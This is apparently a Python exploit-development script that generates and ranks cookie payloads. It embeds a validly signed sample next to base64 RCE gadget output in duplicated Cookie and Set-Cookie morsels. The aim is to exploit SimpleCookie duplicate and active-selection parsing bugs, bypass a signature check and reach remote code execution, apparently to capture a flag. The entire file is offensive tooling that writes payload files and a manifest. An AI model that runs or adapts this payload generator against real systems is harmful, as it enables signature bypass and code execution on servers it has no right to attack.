#!/usr/bin/env python3
"""Build a compact queue for cookie/SimpleCookie inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
import urllib.parse
from pathlib import Path
from typing import Any, Callable

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-cookie-morsel-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def raw_value(value: bytes) -> bytes:
    return value


def quoted_value(value: bytes) -> bytes:
    escaped = value.replace(b"\\", b"\\\\").replace(b'"', b'\\"')
    return b'"' + escaped + b'"'


def pct_value(value: bytes) -> bytes:
    return urllib.parse.quote_from_bytes(value, safe="").encode("ascii")


def morsel(key: bytes, value: bytes, encoder: Callable[[bytes], bytes]) -> bytes:
    return key + b"=" + encoder(value)


def cookie_line(pairs: list[tuple[bytes, bytes]], encoder: Callable[[bytes], bytes]) -> bytes:
    return b"; ".join(morsel(key, value, encoder) for key, value in pairs)


def set_cookie_line(key: bytes, value: bytes, encoder: Callable[[bytes], bytes], attrs: bytes = b"Path=/; SameSite=Lax") -> bytes:
    return b"Set-Cookie: " + morsel(key, value, encoder) + b"; " + attrs


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    encoding = str(rec.get("encoding", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if encoding == "quoted":
        value += 20
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"encoding:{rec.get('encoding')}",
        f"line_shape:{rec.get('line_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    encoders: list[tuple[str, Callable[[bytes], bytes]]] = [
        ("raw", raw_value),
        ("quoted", quoted_value),
        ("percent", pct_value),
    ]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for enc_name, encoder in encoders:
            valid_pairs = [(payload_key, valid_b64), (digest_key, valid_digest)]
            rce_pairs = [(payload_key, rce_b64), (digest_key, valid_digest)]
            rows.extend(
                [
                    ("cookie_duplicate_valid_then_rce", fieldset, enc_name, "cookie", cookie_line(valid_pairs + rce_pairs, encoder)),
                    ("cookie_duplicate_rce_then_valid", fieldset, enc_name, "cookie", cookie_line(rce_pairs + valid_pairs, encoder)),
                    ("cookie_header_valid_then_rce", fieldset, enc_name, "header", b"Cookie: " + cookie_line(valid_pairs, encoder) + b"\nCookie: " + cookie_line(rce_pairs, encoder) + b"\n"),
                    ("cookie_header_rce_then_valid", fieldset, enc_name, "header", b"Cookie: " + cookie_line(rce_pairs, encoder) + b"\nCookie: " + cookie_line(valid_pairs, encoder) + b"\n"),
                    ("set_cookie_valid_then_rce", fieldset, enc_name, "set_cookie", set_cookie_line(payload_key, valid_b64, encoder) + b"\n" + set_cookie_line(digest_key, valid_digest, encoder) + b"\n" + set_cookie_line(payload_key, rce_b64, encoder) + b"\n" + set_cookie_line(digest_key, valid_digest, encoder) + b"\n"),
                    ("set_cookie_rce_then_valid", fieldset, enc_name, "set_cookie", set_cookie_line(payload_key, rce_b64, encoder) + b"\n" + set_cookie_line(digest_key, valid_digest, encoder) + b"\n" + set_cookie_line(payload_key, valid_b64, encoder) + b"\n" + set_cookie_line(digest_key, valid_digest, encoder) + b"\n"),
                    ("cookie_active_next", fieldset, enc_name, "active", cookie_line([(b"current", valid_inner), (b"next", rce_inner), (b"active", b"next")], encoder)),
                    ("cookie_active_current", fieldset, enc_name, "active", cookie_line([(b"next", rce_inner), (b"current", valid_inner), (b"active", b"current")], encoder)),
                ]
            )

    for enc_name, encoder in encoders:
        rows.extend(
            [
                ("cookie_full_inner_duplicate_valid_then_rce", "inner", enc_name, "cookie", cookie_line([(b"inner", valid_inner), (b"inner", rce_inner)], encoder)),
                ("cookie_full_inner_duplicate_rce_then_valid", "inner", enc_name, "cookie", cookie_line([(b"inner", rce_inner), (b"inner", valid_inner)], encoder)),
                ("cookie_full_inner_active_next", "inner", enc_name, "active", cookie_line([(b"current", valid_inner), (b"next", rce_inner), (b"active", b"next")], encoder)),
                ("set_cookie_full_inner_valid_then_rce", "inner", enc_name, "set_cookie", set_cookie_line(b"inner", valid_inner, encoder) + b"\n" + set_cookie_line(b"inner", rce_inner, encoder) + b"\n"),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, encoding, line_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_cookie_{pattern_name}_{fieldset}_{encoding}_{line_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_cookie_morsel",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "encoding": encoding,
                    "line_shape": line_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in Cookie/Set-Cookie style morsels to target SimpleCookie duplicate/active selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_cookie_morsel_rank"] = idx
        rec["inner_cookie_morsel_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "encodings": {}, "line_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("encodings", str(rec.get("encoding"))),
            ("line_shapes", str(rec.get("line_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
